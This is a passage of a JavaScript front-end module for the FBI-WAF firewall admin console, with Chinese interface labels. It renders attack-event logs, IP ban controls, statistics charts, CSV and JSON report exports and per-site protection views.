// FBI-WAF Console Layouts & Unified Security Views
// Zero external CDN, zero HTML string injection, strict CSP compliant.
import { api } from './api.js';
import { el, append, icon, button, badge, notice, empty, panel, field, checkbox, toggle, table, jsonDetails, number, date, lines, list, showDialog, confirmAction, busy, formFeedback, verdictBadge, riskBadge } from './ui.js';

export const pageInfoSafeLine = {
  dashboard: ['监控大屏', '实时监控工作台：实时 QPS 波形、拦截环形概览、趋势曲线与多维防线状态。', 'MONITORING DASHBOARD'],
  screen: ['防护大屏', '全屏实时安全态势指挥大屏。', 'FULLSCREEN COMMAND CENTER'],
  semantic: ['语义分析模块', '三档策略预设与 15 大语义引擎内联四态开关矩阵，实时热生效。', 'SEMANTIC PROTECTION'],
  events: ['攻击事件与日志', '会话级攻击事件聚合、原始攻击日志抽屉、IP 临时拉黑与规则命中多维视图。', 'ATTACK EVENTS & LOGS'],
  statistics: ['统计报表', '综合安全趋势、IP 攻击报表、URI 受攻报表与规则命中排行报表，支持导出 CSV。', 'STATISTICS & REPORTS'],
  posture: ['安全态势', '全站防护健康评分与未加固风险项诊断清单，一键直达修复。', 'SECURITY POSTURE'],
  report: ['防护报告', '周期防护报告在线预览与导出，汇聚流量、拦截、攻击源与运行时证据。', 'PROTECTION REPORT'],
  site_detail: ['应用详情', '8 大横向 Tab 应用级全栈防护工作台（基础/语义/CC/人机/动态与防篡改/DLP/访问控制/CMS与探针）。', 'APPLICATION DETAIL'],
  cms_patches: ['加强规则与 CMS 专项', '内置 26+ CMS / 国产 OA / 中间件虚拟补丁与核心加强规则，实时原子生效。', 'INNER RULES & CMS'],
  geo_bot: ['地区封禁与假蜘蛛', '离线 GeoIP / 云厂商 IDC 访问限制与搜索引擎真假蜘蛛 rDNS 反向校验。', 'GEOIP & BOT VERIFY'],
  captcha: ['人机验证', 'PoW / 滑动题库 / 第三方验证策略、人机白名单与验证通过率观测。', 'HUMAN VERIFICATION'],
  approvals: ['审批记录', '高危安全变更双人复核工作台，支持变更前后 JSON 对比、审批与回滚。', 'CHANGE APPROVALS'],
  policy_ir: ['统一策略内核 (PolicyIR)', '查看五大引擎融合编译的 RCU 不可变策略快照、热加载语义包与版本回滚。', 'UNIFIED POLICY IR'],
  crs4: ['核心规则集与词法 AST', '19 大核心规则族策略、SecLang 兼容审计器与 SQL/XSS 词法 AST 误报调试器。', 'CORE RULES & LEXICAL AST'],
  baseline: ['行为基线与自学习白名单', '统计流量基线学习、自学习精准白名单审核队列与 RASP 反向联动封禁。', 'BASELINE & SELF-LEARNING'],
  dlp_cloak: ['响应 DLP 脱敏与源站隐身', '可配置多类 PII 校验脱敏（ISO7064/Luhn）、HMAC 源站隐身自检与集群封禁广播。', 'DLP & ORIGIN CLOAKING'],
  autoevolve: ['全防御自学习与自迭代中心', '覆盖语义分析、CRS 规则、CMS 补丁、CC/Bot、响应 DLP、融合权重与 RASP/HIPS 的全自动攻击/绕过免疫迭代内核。', 'ALL-DEFENSE SELF-EVOLUTION'],
  zeroday: ['0day 纵深免疫防线', '不依赖 CVE 签名的 6 层结构化防线：解析差异阻断、多重编码异常、反序列化门控、通用 Gadget/原型链、正向 JSON 深度边界与出站后利用熔断。', 'ZERO-DAY DEFENSE'],
};

export async function renderPageSafeLine(name, target, ctx) {
  const map = {
    dashboard: slDashboard,
    screen: slBigscreen,
    semantic: slSemantic,
    events,
    statistics,
    posture,
    report,
    site_detail,
    cms_patches,
    geo_bot,
    captcha,
    approvals,
    policy_ir,
    crs4,
    baseline,
    dlp_cloak,
    autoevolve: slAutoEvolve,
    zeroday: slZeroDay,
  };
  const fn = map[name];
  if (!fn) return false;
  await fn(target, ctx);
  return true;
}

/* ==================== FBI-WAF SVG Chart Helpers (Zero Dependencies) ==================== */
function svgEl(tag, attrs = {}) {
  const node = document.createElementNS('http://www.w3.org/2000/svg', tag);
  for (const [k, v] of Object.entries(attrs)) node.setAttribute(k, String(v));
  return node;
}

function renderTrendChart(points) {
  const wrap = el('div', 'sl-chart-wrap');
  if (!points || !points.length) {
    return append(wrap, empty('暂无时序数据', '业务流量进入后将实时绘制请求与拦截双轨曲线。'));
  }
  const w = 720, h = 210, padL = 42, padR = 16, padT = 16, padB = 28;
  const plotW = w - padL - padR;
  const plotH = h - padT - padB;
  const maxVal = Math.max(1, ...points.map(p => Math.max(Number(p.total || p.requests || 0), Number(p.blocked || 0))));
  const svg = svgEl('svg', { viewBox: `0 0 ${w} ${h}`, class: 'sl-chart-svg', role: 'img', 'aria-label': '请求与拦截趋势图' });

  for (let i = 0; i <= 4; i++) {
    const y = padT + (plotH * i) / 4;
    svg.append(svgEl('line', { x1: padL, y1: y, x2: w - padR, y2: y, class: 'sl-grid-line' }));
    const lbl = svgEl('text', { x: padL - 6, y: y + 4, 'text-anchor': 'end', class: 'sl-axis-lbl' });
    lbl.textContent = String(Math.round(maxVal * (1 - i / 4)));
    svg.append(lbl);
  }

  const xAt = idx => padL + (points.length === 1 ? plotW / 2 : (idx / (points.length - 1)) * plotW);
  const yAt = val => padT + plotH - (Math.min(maxVal, Math.max(0, Number(val || 0))) / maxVal) * plotH;

  const buildPath = key => points.map((p, i) => `${i === 0 ? 'M' : 'L'}${xAt(i).toFixed(1)},${yAt(p[key]).toFixed(1)}`).join(' ');
  const buildArea = key => {
    const line = buildPath(key);
    return `${line} L${xAt(points.length - 1).toFixed(1)},${(padT + plotH).toFixed(1)} L${xAt(0).toFixed(1)},${(padT + plotH).toFixed(1)} Z`;
  };

  svg.append(svgEl('path', { d: buildArea('total'), class: 'sl-area-pass' }));
  svg.append(svgEl('path', { d: buildPath('total'), class: 'sl-line-pass' }));
  svg.append(svgEl('path', { d: buildArea('blocked'), class: 'sl-area-block' }));
  svg.append(svgEl('path', { d: buildPath('blocked'), class: 'sl-line-block' }));

  const step = Math.max(1, Math.floor(points.length / 6));
  points.forEach((p, i) => {
    if (i % step === 0 || i === points.length - 1) {
      const t = svgEl('text', { x: xAt(i), y: h - 8, 'text-anchor': 'middle', class: 'sl-axis-lbl' });
      const raw = String(p.bucket || p.time || i);
      t.textContent = raw.length > 11 ? raw.slice(11, 16) : raw;
      svg.append(t);
    }
  });

  const legend = append(
    el('div', 'sl-chart-legend'),
    append(el('span', 'legend-item'), el('span', 'legend-swatch pass'), el('span', '', '总请求量')),
    append(el('span', 'legend-item'), el('span', 'legend-swatch block'), el('span', '', '安全拦截'))
  );
  return append(wrap, svg, legend);
}

function renderScoreGauge(score, grade) {
  const r = 54, circ = 2 * Math.PI * r;
  const clamped = Math.max(0, Math.min(100, Number(score || 0)));
  const offset = circ * (1 - clamped / 100);
  const tone = clamped >= 85 ? 'good' : clamped >= 60 ? 'warn' : 'bad';
  const svg = svgEl('svg', { viewBox: '0 0 140 140', class: `sl-score-svg tone-${tone}` });
  svg.append(svgEl('circle', { cx: 70, cy: 70, r, class: 'sl-ring-bg' }));
  svg.append(svgEl('circle', { cx: 70, cy: 70, r, class: 'sl-ring-fg', 'stroke-dasharray': circ.toFixed(1), 'stroke-dashoffset': offset.toFixed(1) }));
  const num = svgEl('text', { x: 70, y: 68, 'text-anchor': 'middle', class: 'sl-ring-num' });
  num.textContent = String(clamped);
  const sub = svgEl('text', { x: 70, y: 88, 'text-anchor': 'middle', class: 'sl-ring-sub' });
  sub.textContent = grade || '评估中';
  svg.append(num, sub);
  return append(el('div', 'sl-score-box'), svg);
}

function openSlideDrawer(title, subtitle, bodyNode) {
  document.querySelectorAll('.sl-drawer-backdrop').forEach(n => n.remove());
  const backdrop = el('div', 'sl-drawer-backdrop');
  const drawer = el('aside', 'sl-drawer');
  drawer.setAttribute('role', 'dialog');
  drawer.setAttribute('aria-label', title);
  const close = () => backdrop.remove();
  const closeBtn = button('关闭', close, 'quiet sm', 'close');
  const head = append(el('div', 'sl-drawer-head'), append(el('div'), el('h2', '', title), subtitle ? el('p', 'small', subtitle) : null), closeBtn);
  const content = append(el('div', 'sl-drawer-body'), bodyNode);
  append(drawer, head, content);
  backdrop.append(drawer);
  backdrop.addEventListener('click', e => { if (e.target === backdrop) close(); });
  document.body.append(backdrop);
  closeBtn.focus();
  return { close };
}

function tabBar(tabs, activeKey, onSelect) {
  const bar = el('div', 'sl-tabs');
  bar.setAttribute('role', 'tablist');
  tabs.forEach(([k, label, count]) => {
    const b = el('button', `sl-tab${k === activeKey ? ' active' : ''}`);
    b.type = 'button';
    b.setAttribute('role', 'tab');
    b.setAttribute('aria-selected', String(k === activeKey));
    b.append(document.createTextNode(label));
    if (count !== undefined && count !== null) b.append(el('span', 'sl-tab-count', String(count)));
    b.addEventListener('click', () => onSelect(k));
    bar.append(b);
  });
  return bar;
}

function exportCSV(filename, headers, rows) {
  const esc = v => {
    let s = String(v ?? '');
    if (/^[=+\-@\t\r]/.test(s)) s = "'" + s;
    return `"${s.replace(/"/g, '""')}"`;
  };
  const csv = [headers.map(esc).join(','), ...rows.map(r => r.map(esc).join(','))].join('\r\n');
  const blob = new Blob(['\uFEFF' + csv], { type: 'text/csv;charset=utf-8' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url; a.download = filename; a.click();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}

/* ==================== 1) FBI-WAF 攻击事件 / 攻击日志 / 临时拉黑 / 规则命中 ==================== */
async function events(target, ctx) {
  let activeTab = ctx.params.get('tab') || 'aggregated';
  const [aggRes, alertsRes, bansRes, repRes] = await Promise.allSettled([
    ctx.get('/api/v1/events/aggregated'),
    ctx.get('/api/v1/alerts?limit=200'),
    ctx.get('/api/cc/bans'),
    ctx.get('/api/v1/analytics/reports'),
  ]);
  if (!ctx.active()) return;

  const aggItems = aggRes.status === 'fulfilled' ? list(aggRes.value?.items) : [];
  const rawAlerts = alertsRes.status === 'fulfilled' ? list(alertsRes.value?.alerts) : [];
  const ccBans = bansRes.status === 'fulfilled' ? list(bansRes.value?.bans || bansRes.value) : [];
  const ruleReport = repRes.status === 'fulfilled' ? list(repRes.value?.rule_report) : [];

  const root = el('div', 'stack');
  const body = el('div', 'stack');

  function render() {
    root.replaceChildren(
      tabBar([
        ['aggregated', '攻击事件 (会话聚合)', aggItems.length],
        ['logs', '攻击日志 (融合告警)', rawAlerts.length],
        ['bans', 'IP 临时拉黑记录', ccBans.length],
        ['rules', '规则命中统计', ruleReport.length],
      ], activeTab, k => { activeTab = k; render(); }),
      body
    );

    if (activeTab === 'aggregated') {
      const rows = aggItems.map(ev => [
        append(el('div'), el('strong', 'mono', ev.client_ip), el('div', 'sub', `${ev.country || '未知'}${ev.is_idc ? ' · IDC 机房' : ''}`)),
        ev.site || '—',
        badge(ev.attack_type || 'general', 'bad'),
        el('strong', 'mono', number(ev.count)),
        el('span', 'mono small', ev.latest_uri || '—'),
        el('span', 'small', `${date(ev.first_seen)} ~ ${date(ev.last_seen)}`),
        button('事件详情', () => {
          const detail = append(
            el('div', 'stack'),
            notice(`聚合事件 ${ev.event_id} 共包含 ${ev.count} 次拦截，最高风险分 ${ev.max_score}`, 'warning'),
            table(['字段', '取值'], [
              ['攻击源 IP', `${ev.client_ip} (${ev.country || '未知'})`],
              ['目标站点', ev.site || '—'],
              ['攻击类型', ev.attack_type || '—'],
              ['最近命中规则', ev.latest_rule || '—'],
              ['最近目标 URI', ev.latest_uri || '—'],
              ['关联 TraceID', list(ev.trace_ids).join(', ') || '—'],
            ]),
            append(el('div', 'actions'),
              button('拉黑此 IP (2小时)', async () => {
                try {
                  await api('/api/cc/ban', { method: 'POST', body: { ip: ev.client_ip, seconds: 7200 } });
                  ctx.toast(`已临时封禁 ${ev.client_ip} 7200 秒`);
                } catch (e) { ctx.toast(e.message, 'error'); }
              }, 'danger sm'),
              button('前往融合告警检索', () => ctx.navigate('alerts'), 'sm')
            )
          );
          openSlideDrawer(`攻击事件详情 · ${ev.client_ip}`, `${ev.site} · ${ev.attack_type}`, detail);
        }, 'sm'),
      ]);
      body.replaceChildren(panel('攻击事件列表', '相同攻击者与攻击向量按 10 分钟窗口自动归并，一眼识别持续扫描与定向攻击', table(['攻击源 / 归属', '目标站点', '攻击类型', '拦截次数', '最近路径', '起止时间', '操作'], rows, '当前尚无攻击事件'), button('导出 CSV', () => exportCSV('attack-events.csv', ['IP', '国家', '站点', '类型', '次数', 'URI'], aggItems.map(x => [x.client_ip, x.country, x.site, x.attack_type, x.count, x.latest_uri])), 'sm')));
    } else if (activeTab === 'logs') {
      const rows = rawAlerts.map(a => [
        el('span', 'mono small', a.trace_id),
        a.site_id || '—',
        el('span', 'mono', a.client_ip || '—'),
        verdictBadge(a.verdict),
        riskBadge(a.risk_level),
        el('span', 'small', date(a.updated_at || a.created_at)),
        button('证据抽屉', () => {
          const evRows = list(a.evidences).map(e => {
            const pct = Math.max(8, Math.min(100, Math.round(Number(e.confidence || 0) * 100)));
            const bar = el('div', `sl-ev-bar${pct >= 75 ? ' bad' : ''}`);
            const fill = el('i'); fill.style.width = `${pct}%`; bar.append(fill);
            return [e.source || '—', badge(e.attack_type || '—', 'bad'), append(el('div', 'row'), bar, el('span', 'mono small', `${pct}%`)), e.reason || '—'];
          });
          const statusBanner = append(
            el('div', `sl-drawer-status${a.verdict === 1 || a.verdict === 'ALLOW' ? ' good' : ''}`),
            append(el('div'), el('strong', '', `裁决：${a.verdict === 3 || a.verdict === 'BLOCK' ? '已阻断' : a.verdict === 2 || a.verdict === 'OBSERVE' ? '观察放行' : '正常放行'}`), el('div', 'small mono', `TraceID: ${a.trace_id} · 融合分: ${number(a.fusion_score, 2)}`)),
            riskBadge(a.risk_level)
          );
          const httpPreview = el('pre', 'sl-http-box', `${a.method || 'GET'} ${a.uri || '/'} HTTP/1.1\nHost: ${a.site_id || '—'}\nX-Client-IP: ${a.client_ip || '—'}\nX-Trace-ID: ${a.trace_id}`);
          const drawerContent = append(
            el('div', 'stack'),
            statusBanner,
            panel('多引擎融合证据瀑布', '同一 TraceID 贯穿 SecLang/CRS · 词法AST · CMS · CC · RASP/HIPS', table(['检测引擎', '攻击类型', '置信度', '命中依据'], evRows, '无细分证据项')),
            panel('请求特征快照', '已脱敏安全展示', append(el('div', 'panel-body'), httpPreview)),
            jsonDetails(a, '查看完整服务端 JSON'),
            append(el('div', 'actions'),
              button('标记误报并生成白名单建议', async () => {
                try {
                  await api('/api/v1/baseline/recommendations', { method: 'POST', body: { site_id: a.site_id || 'default', route: a.uri || '/', param: '', rule_id: list(a.evidences)[0]?.attack_type || 'fusion', reason: `控制台从 TraceID ${a.trace_id} 标记误报`, ttl_sec: 604800 } });
                  ctx.toast('已生成精准白名单推荐，请前往「行为基线与自学习」审批');
                } catch (e) { ctx.toast(e.message, 'error'); }
              }, 'primary sm'),
              a.client_ip ? button('临时封禁源 IP (2h)', async () => {
                try { await api('/api/cc/ban', { method: 'POST', body: { ip: a.client_ip, seconds: 7200 } }); ctx.toast(`已封禁 ${a.client_ip} 7200 秒`); }
                catch (e) { ctx.toast(e.message, 'error'); }
              }, 'danger sm') : null,
              button('回灌自学习免疫', async () => {
                try {
                  const r = await api('/api/v1/autoevolve/ingest', { method: 'POST', body: { kind: 'bypass_detected', source: 'operator', site_id: a.site_id || '', path: a.uri || '/', payload: list(a.evidences)[0]?.reason || a.uri || a.trace_id, attack_type: list(a.evidences)[0]?.attack_type || 'generic_evasion', trace_id: a.trace_id } });
                  ctx.toast(`自迭代完成，已生成 ${list(r.artifacts).length} 项跨模块防御产物`);
                } catch (e) { ctx.toast(e.message, 'error'); }
              }, 'sm')
            )
          );
          openSlideDrawer(`攻击日志详情 · ${a.trace_id}`, `站点 ${a.site_id || '—'} · ${date(a.created_at)}`, drawerContent);
        }, 'sm'),
      ]);
      body.replaceChildren(panel('原始攻击日志', '展示逐条请求裁决记录，点击「证据抽屉」查看五引擎融合判定细节', table(['TRACE ID', '站点', '来源 IP', '裁决', '风险', '时间', '操作'], rows, '当前暂无攻击日志')));
    } else if (activeTab === 'bans') {
      const rows = ccBans.map(b => [
        el('span', 'mono', b.ip || b.IP),
        el('span', 'small', date(b.until || b.expires_at || b.ExpiresAt)),
        button('立即解封', async ev => {
          await busy(ev.currentTarget, async () => {
            try {
              await api('/api/cc/unban', { method: 'POST', body: { ip: b.ip || b.IP } });
              ctx.toast(`已解封 ${b.ip || b.IP}`);
              await ctx.reload();
            } catch (e) { ctx.toast(e.message, 'error'); }
          });
        }, 'sm danger'),
      ]);
      body.replaceChildren(panel('IP 临时拉黑记录', 'CC 防护、阶梯封禁与人工拉黑生效中的 IP 列表，支持一键解封', table(['被封禁 IP', '预计解封时间', '操作'], rows, '当前没有生效中的临时封禁 IP')));
    } else {
      const rows = ruleReport.map(r => [
        el('span', 'mono', r.rule_id),
        el('strong', 'mono', number(r.hits)),
        el('span', 'mono', number(r.blocked)),
        el('span', 'mono small', r.sample_uri || '—'),
        el('span', 'small', date(r.last_seen)),
      ]);
      body.replaceChildren(panel('规则命中统计报表', '精准追踪每一条 SecLang / CRS / 语义 / CMS 规则的实际命中贡献', table(['规则 ID', '总命中', '阻断次数', '样本路径', '最近命中'], rows, '当前暂无规则命中记录')));
    }
  }

  render();
  target.replaceChildren(root);
}

/* ==================== 2) FBI-WAF 统计报表 (4 视图) ==================== */
async function statistics(target, ctx) {
  const [tsRes, repRes, ovRes] = await Promise.allSettled([
    ctx.get('/api/v1/stats/timeseries'),
    ctx.get('/api/v1/analytics/reports'),
    ctx.get('/api/v1/analytics/overview'),
  ]);
  if (!ctx.active()) return;
  const ts = tsRes.status === 'fulfilled' ? list(tsRes.value?.points || tsRes.value?.series || tsRes.value) : [];
  const rep = repRes.status === 'fulfilled' ? (repRes.value || {}) : {};
  const an = ovRes.status === 'fulfilled' ? (ovRes.value || {}) : {};

  let tab = 'overview';
  const root = el('div', 'stack');
  const pane = el('div', 'stack');

  function draw() {
    root.replaceChildren(
      tabBar([
        ['overview', '流量与攻击趋势'],
        ['ip', 'IP 攻击报表', list(rep.ip_report).length],
        ['uri', 'URI 受攻报表', list(rep.uri_report).length],
        ['rule', '规则命中报表', list(rep.rule_report).length],
      ], tab, k => { tab = k; draw(); }),
      pane
    );
    if (tab === 'overview') {
      const kpis = append(
        el('div', 'kpi-strip kpi-4'),
        ...[
          ['总请求量', number(an.requests_total), `PV ${number(an.pv_total)} · UV ${number(an.uv_total)}`],
          ['累计拦截', number(an.blocked_total), `拦截率 ${number(an.block_4xx_rate, 2)}%`],
          ['实时 QPS', number(an.qps_5s, 2), '5s 滑动窗口'],
          ['独立攻击 IP', number(an.attack_ips), `总独立 IP ${number(an.unique_ips)}`],
        ].map(([l, v, m]) => append(el('div', 'kpi-cell'), el('div', 'kpi-label', l), el('div', 'kpi-num', v), el('div', 'kpi-meta', m)))
      );
      pane.replaceChildren(kpis, panel('实时请求与拦截趋势曲线', '全站流量与拦截量双轨对比视图', renderTrendChart(ts)));
    } else if (tab === 'ip') {
      const ips = list(rep.ip_report);
      pane.replaceChildren(panel('IP 攻击来源报表', '按攻击源聚合归属地、IDC 属性、攻击向量与阻断数', table(['攻击源 IP', '归属地 / IDC', '总事件', '阻断数', '涉及攻击类型', '最近活跃'], ips.map(r => [
        el('span', 'mono', r.ip),
        `${r.country || '未知'}${r.is_idc ? ' (IDC)' : ''}`,
        number(r.total),
        badge(number(r.blocked), r.blocked > 0 ? 'bad' : ''),
        list(r.types).join(', ') || '—',
        date(r.last_seen),
      ]), '暂无 IP 攻击报表数据'), button('导出 IP 报表 CSV', () => exportCSV('ip-report.csv', ['IP', '归属地', 'IDC', '总事件', '阻断数', '类型'], ips.map(r => [r.ip, r.country, r.is_idc, r.total, r.blocked, list(r.types).join(';')])), 'sm')));
    } else if (tab === 'uri') {
      const uris = list(rep.uri_report);
      pane.replaceChildren(panel('URI 受攻击路径报表', '识别最常被扫描与攻击的业务接口路径', table(['受访路径 (URI)', '所属站点', '总命中', '阻断数', '主攻击类型'], uris.map(r => [
        el('span', 'mono', r.uri), r.site || '—', number(r.total), badge(number(r.blocked), r.blocked > 0 ? 'bad' : ''), r.top_type || '—',
      ]), '暂无 URI 报表数据'), button('导出 URI 报表 CSV', () => exportCSV('uri-report.csv', ['URI', '站点', '总命中', '阻断数', '类型'], uris.map(r => [r.uri, r.site, r.total, r.blocked, r.top_type])), 'sm')));
    } else {
      const rules = list(rep.rule_report);
      pane.replaceChildren(panel('规则命中排行报表', '统计每条检测规则的命中频次与阻断效率', table(['规则 ID', '命中次数', '阻断次数', '代表路径', '最近命中'], rules.map(r => [
        el('span', 'mono', r.rule_id), number(r.hits), badge(number(r.blocked), r.blocked > 0 ? 'bad' : ''), el('span', 'mono small', r.sample_uri || '—'), date(r.last_seen),
      ]), '暂无规则命中报表数据'), button('导出规则报表 CSV', () => exportCSV('rule-report.csv', ['RuleID', 'Hits', 'Blocked', 'SampleURI'], rules.map(r => [r.rule_id, r.hits, r.blocked, r.sample_uri])), 'sm')));
    }
  }
  draw();
  target.replaceChildren(root);
}

/* ==================== 3) FBI-WAF 安全态势 (健康分 + 一键加固) ==================== */
async function posture(target, ctx) {
  const [repRes, snapRes] = await Promise.allSettled([
    ctx.get('/api/v1/analytics/reports'),
    ctx.get('/api/v1/policy-snapshot'),
  ]);
  if (!ctx.active()) return;
  const p = (repRes.status === 'fulfilled' && repRes.value?.posture) || { score: 0, grade: '未获取', findings: [] };
  const snap = (snapRes.status === 'fulfilled' && snapRes.value?.current) || {};
  const findings = list(p.findings);

  const summaryCard = append(
    el('div', 'sl-posture-hero'),
    renderScoreGauge(p.score, p.grade),
    append(
      el('div', 'sl-posture-meta'),
      el('h2', '', `当前安全健康度：${p.score} 分（${p.grade}）`),
      el('p', 'small', `基于真实在线配置、HTTPS 加密覆盖、语义引擎、CMS 补丁与假蜘蛛校验实时计算。PolicyIR 修订 #${snap.revision || 0}（Hash: ${snap.hash || '—'}）`),
      append(el('div', 'row'),
        badge(`待加固项 ${findings.length}`, findings.length > 0 ? 'warn' : 'good', true),
        badge(`受保护站点 ${number(snap.site_count)}`, 'info'),
        badge(`生效规则 ${number(snap.active_rules)} (预筛 ${number(snap.gated_rules)})`, 'good'),
        badge(`CMS 补丁 ${number(snap.cms_profiles)} 项`, 'good')
      )
    )
  );

  const findingRows = findings.map(f => [
    badge(f.severity === 'high' ? '高风险' : f.severity === 'medium' ? '中风险' : '建议优化', f.severity === 'high' ? 'bad' : f.severity === 'medium' ? 'warn' : 'info'),
    append(el('div'), el('strong', '', f.title), el('div', 'sub', f.detail)),
    button(f.action || '立即加固', () => ctx.navigate(f.route || 'settings'), 'sm primary'),
  ]);

  target.replaceChildren(append(
    el('div', 'stack'),
    panel('全局安全态势评分', '实时配置巡检与纵深防御覆盖评估', summaryCard, button('查看 PolicyIR 快照', () => ctx.navigate('policy_ir'), 'sm')),
    panel('未加固风险项清单', '点击右侧按钮直接跳转到对应防护策略页完成加固', table(['风险级别', '风险项与说明', '处置'], findingRows, '全部安全基线检查均已通过，暂无待加固项！'))
  ));
}

/* ==================== 4) FBI-WAF 防护报告预览与导出 ==================== */
async function report(target, ctx) {
  const [ovRes, anRes, repRes] = await Promise.allSettled([
    ctx.get('/api/v1/stats/overview'),
    ctx.get('/api/v1/analytics/overview'),
    ctx.get('/api/v1/analytics/reports'),
  ]);
  if (!ctx.active()) return;
  const ov = ovRes.status === 'fulfilled' ? (ovRes.value || {}) : {};
  const an = anRes.status === 'fulfilled' ? (anRes.value || {}) : {};
  const rep = repRes.status === 'fulfilled' ? (repRes.value || {}) : {};
  const postureData = rep.posture || { score: 0, grade: '—', findings: [] };

  const reportPayload = {
    generated_at: new Date().toISOString(),
    product: `FBI-WAF v${ov.version || '2.3.0'}`,
    posture: postureData,
    traffic: { total: an.requests_total || 0, blocked: an.blocked_total || 0, qps_5s: an.qps_5s || 0, attack_ips: an.attack_ips || 0 },
    top_attack_ips: list(rep.ip_report).slice(0, 10),
    top_targeted_uris: list(rep.uri_report).slice(0, 10),
    top_triggered_rules: list(rep.rule_report).slice(0, 10),
  };

  const downloadJSON = () => {
    const blob = new Blob([JSON.stringify(reportPayload, null, 2)], { type: 'application/json;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a'); a.href = url; a.download = `fbiwaf-protection-report-${new Date().toISOString().slice(0, 10)}.json`; a.click();
    setTimeout(() => URL.revokeObjectURL(url), 1000);
  };

  const preview = append(
    el('div', 'sl-report-paper'),
    append(el('div', 'sl-report-header'),
      append(el('div'), el('div', 'eyebrow', 'PROTECTION SUMMARY REPORT'), el('h2', '', 'FBI-WAF 安全防护运行报告'), el('p', 'small', `生成时间：${date(reportPayload.generated_at)} · 引擎版本：${reportPayload.product}`)),
      badge(`安全评分 ${postureData.score} (${postureData.grade})`, postureData.score >= 85 ? 'good' : 'warn', true)
    ),
    append(el('div', 'kpi-strip kpi-4'),
      ...[
        ['总检测请求', number(an.requests_total), `PV ${number(an.pv_total)}`],
        ['累计拦截攻击', number(an.blocked_total), `拦截占比 ${number(an.block_4xx_rate, 2)}%`],
        ['独立攻击源 IP', number(an.attack_ips), `总独立 IP ${number(an.unique_ips)}`],
        ['安全健康分', `${postureData.score} / 100`, `${list(postureData.findings).length} 项待加固`],
      ].map(([l, v, m]) => append(el('div', 'kpi-cell'), el('div', 'kpi-label', l), el('div', 'kpi-num', v), el('div', 'kpi-meta', m)))
    ),
    append(el('div', 'grid'),
      panel('Top 攻击来源 IP', '按拦截与事件总数排序', table(['IP', '归属', '总事件', '阻断'], list(rep.ip_report).slice(0, 5).map(r => [el('span', 'mono', r.ip), r.country || '—', number(r.total), number(r.blocked)]), '暂无攻击源记录')),
      panel('Top 受攻业务 URI', '高频攻击目标接口', table(['URI', '站点', '命中', '主类型'], list(rep.uri_report).slice(0, 5).map(r => [el('span', 'mono', r.uri), r.site || '—', number(r.total), r.top_type || '—']), '暂无受攻路径记录'))
    )
  );

  target.replaceChildren(panel(
    '防护报告在线预览',
    '所有指标均来自实时引擎审计与统计，清空日志即真实空态',
    preview,
    append(el('div', 'actions'),
      button('导出 JSON 报告', downloadJSON, 'primary sm'),
      button('导出汇总 CSV', () => exportCSV('fbiwaf-report-ips.csv', ['IP', '归属地', '总事件', '阻断数'], list(rep.ip_report).map(r => [r.ip, r.country, r.total, r.blocked])), 'sm'),
      button('打印 / 另存 PDF', () => window.print(), 'sm')
    )
  ));
}

/* ==================== 5) FBI-WAF 应用详情 8 大横向 Tab ==================== */
async function site_detail(target, ctx) {
  const sitesRes = await ctx.get('/api/v1/sites');
  if (!ctx.active()) return;
  const allSites = list(sitesRes.sites);
  if (!allSites.length) {
    target.replaceChildren(panel('应用详情', '尚未配置任何受保护应用', empty('暂无站点', '请先在「应用管理」中添加站点。'), button('前往应用管理', () => ctx.navigate('sites'), 'primary sm')));
    return;
  }
  let siteId = ctx.params.get('id') || allSites[0].id;
  let s = allSites.find(x => x.id === siteId) || allSites[0];
  let tab = ctx.params.get('tab') || 'overview';

  const [cmsRes, geoRes, botRes, probeRes, upRes] = await Promise.allSettled([
    ctx.get('/api/v1/cms-profiles'),
    ctx.get('/api/v1/geoip'),
    ctx.get('/api/v1/bot-policy'),
    ctx.get('/api/v1/rasp/probes'),
    ctx.get(`/api/v1/sites/${encodeURIComponent(s.id)}/upstreams`),
  ]);
  if (!ctx.active()) return;
  const cmsItems = cmsRes.status === 'fulfilled' ? list(cmsRes.value?.items) : [];
  const geoPol = geoRes.status === 'fulfilled' ? (geoRes.value?.policy || {}) : {};
  const botPol = botRes.status === 'fulfilled' ? (botRes.value?.policy || {}) : {};
  const probes = probeRes.status === 'fulfilled' ? list(probeRes.value?.probes) : [];
  const upPool = upRes.status === 'fulfilled' ? (upRes.value || {}) : {};
  const upNodes = list(upPool.nodes);

  const root = el('div', 'stack');
  const pane = el('div', 'stack');

  const selector = el('select', 'sl-site-select');
  allSites.forEach(item => {
    const o = el('option', '', `${item.name || item.id} (${list(item.domains).join(', ') || item.id})`);
    o.value = item.id;
    if (item.id === s.id) o.selected = true;
    selector.append(o);
  });
  selector.addEventListener('change', () => ctx.navigate('site_detail', { id: selector.value, tab }));

  const banner = append(
    el('div', 'sl-site-banner'),
    append(el('div', 'row'),
      el('strong', '', '当前应用：'), selector,
      badge(s.mode === 'block' ? '阻断防护中' : s.mode === 'monitor' ? '观察模式' : '已停用', s.mode === 'block' ? 'good' : s.mode === 'monitor' ? 'warn' : '', true),
      badge(s.force_https || s.ssl?.cert_file ? 'HTTPS 已启用' : '仅 HTTP', s.force_https || s.ssl?.cert_file ? 'good' : 'warn'),
      badge(s.run_mode === 'mirror' ? '旁路镜像' : s.run_mode === 'cloud_gateway' ? '云网关隐身' : '反向代理', 'info')
    ),
    append(el('div', 'actions'),
      button('返回应用列表', () => ctx.navigate('sites'), 'sm'),
      button('融合策略精调', () => ctx.navigate('policy', { site: s.id }), 'sm primary')
    )
  );

  const tabs = [
    ['overview', '① 应用概览'],
    ['basic', '② 基础与隐身'],
    ['defense', '③ 语义与攻击防护'],
    ['cc', '④ CC 与限速'],
    ['captcha', '⑤ 人机与等候室'],
    ['web', '⑥ 动态·防篡改·DLP'],
    ['acl', '⑦ 访问控制与认证'],
    ['cms_rasp', '⑧ CMS 专项与探针'],
  ];

  function draw() {
    root.replaceChildren(banner, tabBar(tabs, tab, k => { tab = k; draw(); }), pane);
    if (tab === 'overview') {
      const lbLabel = upPool.load_balance || s.load_balance || 'weighted_round_robin';
      const upTitle = upNodes.length > 1
        ? `${upNodes.length} 节点 (${upPool.coexist_http_https ? 'HTTP+HTTPS 共存' : `${upPool.healthy_count || upNodes.length} 健康`})`
        : (s.upstream || '—');
      pane.replaceChildren(
        append(el('div', 'kpi-strip kpi-4'),
          ...[
            ['应用 ID', s.id, '唯一标识'],
